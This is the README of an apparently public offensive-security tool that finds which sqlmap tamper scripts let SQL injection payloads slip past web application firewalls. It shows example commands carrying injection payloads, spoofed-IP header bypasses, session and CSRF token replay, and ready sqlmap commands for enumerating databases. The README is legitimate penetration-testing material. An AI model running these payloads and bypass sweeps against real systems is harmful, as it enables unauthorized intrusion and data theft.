# Tamper — SQLMap Tamper Suggester v2.0

**Tamper** tests [sqlmap](https://github.com/sqlmapproject/sqlmap) tamper scripts
against a target URL to find WAF/IDS/IPS bypasses. Give it a blocked payload
and it tells you which tamper(s) will get it through.

---

## Features

- **79 SQLMap tamper scripts** across 4 DBMS families (general, mysql, mssql, postgresql)
- **62 WAF detectors** — identifies which firewall is protecting the target
- **Auto-combination** — chains tampers together when no single tamper works
- **Combo progress bar** — live counter during auto-combination sweeps
- **Tamper priorities** — most effective tampers (space2comment, between, etc.) tested first
- **Content-aware detection** — `--success-regex` / `--failure-regex` for real bypass detection
- **All injection points** — tests every GET param, POST param, and header in one pass
- **Multi-payload** — feed a file of payloads (`-p @payloads.txt`)
- **Rate limiting** — `--delay` between requests with proper thread-safe serialization
- **Network retry** — 2 retries with backoff on timeouts/connection errors, plus auto-retry with exponential backoff on 429/503 rate limits
- **Adaptive re-baseline** — if the target starts rate-limiting mid-run, Tamper re-fetches a clean baseline instead of comparing against a throttled one
- **Token refresh** — after repeated 401s the cookie jar/tokens are re-established automatically
- **Response diffing** — verbose mode shows code/size/header changes vs baseline
- **WAF header bypass** — 37 spoofed-IP headers (X-Forwarded-For, X-Real-IP, …) rotated one-per-request or swept exhaustively against every tamper
- **Header attribution** — `--verbose` reports which WAF header produced a bypass; the best-performing header is reused during auto-combination
- **Injection-point attribution** — every hit reports the exact surface that worked (`via GET:id`, `via POST:user`, `via header:…`) in console and `-o` output
- **Pruned sweep** — no-op and duplicate tamper outputs are skipped before testing
- **Early exit** — `--stop-on-first` halts the sweep at the first bypass found
- **sqlmap command hint** — prints a copy-paste `sqlmap.py` command with the winning tampers
- **Auto-session** — `--session` keeps a live cookie jar (PHPSESSID, SID, cf_token, …) from `Set-Cookie` and replays it on every request
- **CSRF/token handling** — `--fetch-tokens` auto-detects csrf_token, authenticity_token, access_token, etc. in response bodies and injects them as headers + POST params
- **JSON Lines output** — `-o results.json` for scripting
- **SOCKS5 / HTTP proxy** — route through Burp or Tor

---

## Installation

```bash
git clone https://github.com/KingPKingP/Tamper.git
cd Tamper
python3 -m venv .venv
source .venv/bin/activate
python -m pip install -r requirements.txt
python tamper.py --help          # Python 3.7+
```

The dependencies are optional by feature. Install them only if you need the
corresponding options:

```bash
python -m pip install PySocks        # enables --socks5 support
python -m pip install humanfriendly  # improves the -g table
```

If you do not need those features, the CLI can run without installing the
optional packages.

Only test systems you own or are explicitly authorized to assess. Use
`--dry-run` first when checking a new request shape.

---

## Quick usage

```bash
# Find a blocked payload with sqlmap, then:
python tamper.py \
  -u 'http://target.com/index.php?id=Price_ASC' \
  -p "') AND 8716=4837 AND ('yajr'='yajr" \
  --random-agent -v

# Use the suggested tamper with sqlmap:
python sqlmap.py -u 'http://target.com/index.php?id=Price_ASC' --dbs \
  --random-agent -v 3 --tamper=versionedkeywords,space2comment
```

---

## Options

| Flag | Description |
|------|-------------|
| `-u, --url` | Target URL |
| `-p, --payload` | Blocked payload, or `@/path/to/file.txt` |
| `-d, --dbms` | `general`, `mysql`, `mssql`, `postgresql` (default: `general`) |
| `-m, --method` | `GET` or `POST` (default: `GET`) |
| `-D, --data` | POST body data |
| `-C, --concat` | Manual tamper chain, e.g. `"equaltolike,htmlencode"` |
| `-H, --headers` | Request header (repeatable) |
| `-a, --agent` | HTTP User-Agent |
| `-c, --cookie` | HTTP Cookie |
| `-r, --random-agent` | Use a random User-Agent from `db/user_agents.txt` |
| `-A, --allow-redirect` | Follow 30x redirects |
| `-t, --timeout` | Request timeout in seconds |
| `-v, --verbose` | Show per-tamper results + response diffs |
| `-g, --get-tampers` | List all 79 available tampers |
| `--list-waf` | List all 62 WAF detectors |
| `--threads` | Concurrent workers (default: 5) |
| `--proxy` | HTTP proxy, e.g. `http://127.0.0.1:8080` |
| `--socks5` | SOCKS5 proxy, e.g. `127.0.0.1:9050` |
| `--delay` | Delay between requests in seconds (default: 0) |
| `--auto-combine` | Auto-chain tampers (default: on) |
| `--no-auto-combine` | Disable auto-combination |
| `--max-depth` | Max tamper chain depth (default: 3) |
| `--success-regex` | Regex that MUST match response body for a pass |
| `--failure-regex` | Regex that MUST NOT match response body |
| `--waf-headers` | Rotate WAF-bypass headers (X-Forwarded-For, etc.), one per request |
| `--waf-headers-all` | Test every tamper against every WAF-bypass header individually |
| `--session` | Keep a cookie jar from `Set-Cookie` (PHPSESSID, SID, …) and replay it |
| `--fetch-tokens` | Auto-detect CSRF/auth tokens in bodies; inject as headers + POST params |
| `--stop-on-first` | Stop testing as soon as the first bypass is found |
| `--verify-ssl` | Verify SSL certificates (disabled by default) |
| `-o, --output` | Save results to JSON Lines file |

---

## Injection points

Tamper detects and tests all available injection surfaces automatically.

### Explicit marker (`%%...%%` or `*`)

SQLMap-style `*` and legacy `%%...%%` markers pin the payload to an exact
spot in the URL, POST body, or header.

```bash
# GET — SQLMap-style marker
python tamper.py -u "http://target.com/index/id/*" -p "PAYLOAD"

# POST
python tamper.py -u "http://target.com/" -m POST -D 'id=%%10%%' -p "PAYLOAD"
# or: -D 'id=1*'

# Headers
python tamper.py -u "http://target.com/" \
  -H 'User-Agent: Mozilla/5.0%%inject%%' -p "PAYLOAD"
# or: -H 'X-Custom: *'
```

A `*` can appear in both the URL and `-D` data at once; any explicit marker
takes priority over automatic detection.

### Automatic detection

Without a marker, Tamper injects into every `key=value` pair in the URL and/or POST data. Both GET and POST are probed in a single run.

```bash
python tamper.py -u "http://target.com/page.php?cat=1" \
  -D "search=test" -p "' OR 1=1--"
```

---

## WAF header bypass

Some WAFs whitelist requests that carry a trusted source-IP header
(`X-Forwarded-For`, `X-Real-IP`, `X-Client-IP`, …). Tamper ships 37 such
headers and can use them in two modes:

### Rotate one-per-request (`--waf-headers`)

Each request carries a single bypass header, cycling through all 37 across the
run. Cheap, but attribution is fuzzy — a tamper is only tested with whichever
header happens to be up.

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --waf-headers -v
```

### Exhaustive sweep (`--waf-headers-all`)

Every tamper is tested against every header individually, so a bypass can be
attributed to a specific header. Verbose output shows it inline:
`"between" via POST:user (header: X-True-IP)`.

If the sweep finds no single-tamper bypass, the header that produced the most
near-miss (2xx/3xx) responses is automatically reused for every combination
during auto-combination, instead of being rotated at random.

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --waf-headers-all -v

# For 79 tampers × 37 headers expect ~2,900 requests
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --waf-headers-all --threads 10 --delay 0.2 -v
```

Headers you set explicitly with `-H` are never overridden.

---

## Injection-point reporting & early exit

Every bypass is attributed to the exact injection surface that worked —
`via GET:id`, `via POST:user`, or `via header:X-Forwarded-For` — so you know
which parameter to hand to sqlmap:

```bash
python tamper.py -u "http://target.com/page.php?id=1&cat=2" \
  -m POST -D "user=admin&pass=x" -p "' OR 1=1--"

# return HTTP code "200", a potential tamper is found: "charencode" via POST:user
# return HTTP code "200", a potential tamper is found: "space2comment" via GET:id
```

Results saved with `-o` record the same detail in the `injection` field.

With `--stop-on-first`, the sweep halts the moment the first bypass is found and
cancels the remaining tampers — great for fast recon where one working tamper
is enough:

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --stop-on-first
```

Before testing, the sweep prunes tampers whose transform leaves the payload
unchanged and collapses duplicates that produce identical output — fewer
requests, same coverage.

---

## Rate limiting

`429 Too Many Requests` and `503 Service Unavailable` are retried with
exponential backoff (1s, 2s, 4s …) instead of being counted as "blocked".
Each retry is logged and tallied in the end-of-run error summary.

If the target keeps throttling, Tamper re-fetches a clean baseline
(`target rate-limited — refreshing baseline...`) so later comparisons aren't
made against a throttled response. If the baseline itself is 429, slow down
first — raise `--delay`, lower `--threads`, and consider
`--random-agent --session`.

---

## Sessions & CSRF tokens

Many WAFs (or the apps behind them) require a valid session cookie and a CSRF
token on each request. Tamper can fetch and replay both automatically:

```bash
python tamper.py -u "http://target.com/login.php" -m POST \
  -D "user=admin&pass=x" -p "' OR 1=1--" \
  --session --fetch-tokens -v
```

- `--session` — captures every `Set-Cookie` (PHPSESSID, SID, cf_token, …) and
  sends it back on all subsequent requests. Before testing, Tamper issues one
  plain GET to establish the session.
- `--fetch-tokens` — regex-scans each response body for common token names
  (`csrf_token`, `csrf-token`, `authenticity_token`, `_token`, `cf_token`,
  `access_token`, …) in hidden inputs, `<meta>` tags, and JS/JSON assignments,
  then replays them as `X-CSRF-Token`-style headers and as extra POST params.
  Existing POST fields are left untouched (no double-encoding).
- Values already supplied via `-c/--cookie` or `-H` take precedence and are
  never overwritten by the jar.

---

## Tamper priority

Add a `__tamper_priority__` integer to any tamper file to control evaluation order. Higher values tried first (default `0`). 9 tampers already have built-in priorities.

```python
# tamper/general_base64encode.py
__tamper_priority__ = 10

def general_base64encode(payload):
    ...
```

---

## Reading the output

Every test is compared against the **baseline** — one clean request with no
payload. Lines to watch for:

| Output | Meaning |
|--------|---------|
| `return HTTP code "200", a potential tamper is found: "X" via GET:id` | A bypass — the WAF let the payload through. `via …` pinpoints which injection surface worked. **This is a win.** |
| `return HTTP error code: "403" for tamper "X"  diff: code 200→403` | Still blocked. The `diff` shows what changed vs baseline (bigger body + `content-type changed` = the WAF's block page). Expected noise during sweeps. |
| `rate limited (429) — backing off 1.0s, retry 1/3` | The target throttled the request; it was retried with backoff. Repeated hits mean you should slow down. |
| `target rate-limited — refreshing baseline...` | After several throttled responses Tamper re-fetched a clean baseline so comparisons stay valid. |
| `auth tokens appear stale (repeated 401) — refreshing session...` | Tokens/cookies were re-established after a burst of 401s. |
| `diff: code 429→400` | **Your baseline was 429 (rate-limited)**, not 200. You're being throttled — results are unreliable until you slow down. |
| `size +1496` / `size -17` | Body size delta vs baseline. A +1KB jump with a content-type change is typically a WAF error page, not your app. |

If the baseline itself is 429, the target is rate-limiting you: raise
`--delay`, lower `--threads`, and consider `--random-agent --session` to look
like a real browser.

---

## Suggested sqlmap command

At the end of every successful run Tamper prints a ready-to-paste sqlmap
command with the winning tampers, the HTTP method/data, and a comment showing
which injection surfaces worked:

```text
  suggested sqlmap command:

  python sqlmap.py -u "http://target.com/page.php?id=1" -D "user=admin&pass=x" --tamper="space2comment,equaltolike" --dbms=mysql    # worked via: POST:user
```

---

## Example workflow

See [HOWTO.md](HOWTO.md) for a full walkthrough.

Run the test suite after making changes:

```bash
python -m unittest discover -s tests -v
```

```bash
# 1. List available tampers and WAF detectors
python tamper.py -g
python tamper.py --list-waf

# 2. Scan with content checks, rate-limiting, auto-combine, and save
python tamper.py \
  -u "http://target.com/page.php?id=1" \
  -p "') AND 8716=4837 AND ('yajr'='yajr" \
  --dbms mysql --random-agent --delay 0.3 --threads 8 \
  --failure-regex "blocked|captcha" \
  --auto-combine --max-depth 3 \
  -o results.json -v

# 3. Use with sqlmap
python sqlmap.py -u 'http://target.com/page.php?id=1' --dbs \
  --tamper=versionedkeywords,space2comment
```

---
![screenshot](img/nr1.png)
![screenshot](img/nr2.png)

## Credits

- **Original Author:** M'hamed Outaadi ([@m4ll0k](https://github.com/m4ll0k))
- **Mod by:** KingP — threading fixes, priority system, combo progress bar, WAF probe fix, `--list-waf`, retry logic, 15+ bug fixes
- Inspired by [sqlmap](https://github.com/sqlmapproject/sqlmap)
